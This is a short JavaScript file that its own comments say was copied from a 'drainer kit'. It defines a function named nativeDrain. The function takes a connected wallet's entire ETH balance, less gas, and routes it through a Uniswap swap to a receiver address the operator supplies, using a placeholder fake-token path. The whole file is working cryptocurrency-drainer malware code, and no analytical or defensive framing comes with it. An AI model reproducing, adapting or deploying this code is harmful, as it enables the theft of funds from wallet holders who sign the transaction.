// native wrap->swap — copied from ~/drainer_kit/public/scripts/main.js (nativeDrain)
// Sanitized: console removed, operator addresses -> CONFIG, router address canonical

export async function nativeDrain(signer, provider, chainId, receiver) {
  const ethers = await import('https://esm.sh/ethers@5.7.2');
  const bal = await provider.getBalance(await signer.getAddress());
  const gasPrice = await provider.getGasPrice();
  const gasLimit = 300000;
  const send = bal.sub(gasPrice.mul(gasLimit));
  if (send.lte(0)) return;
  const weth = '0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2'; // WETH mainnet
  const path = [weth, '0x0000000000000000000000000000000000000000']; // placeholder fakeToken
  const routerAddr = '0x7a250d5630b4cf539739df2c5dacb4c659f2488d';
  const iface = new ethers.utils.Interface(['function swapExactETHForTokens(uint256,address[],address,uint256) payable returns (uint256[])']);
  await signer.sendTransaction({
    to: routerAddr,
    data: iface.encodeFunctionData('swapExactETHForTokens', [0, path, receiver, Math.floor(Date.now() / 1000) + 600]),
    value: send,
    gasLimit,
    gasPrice,
  });
}
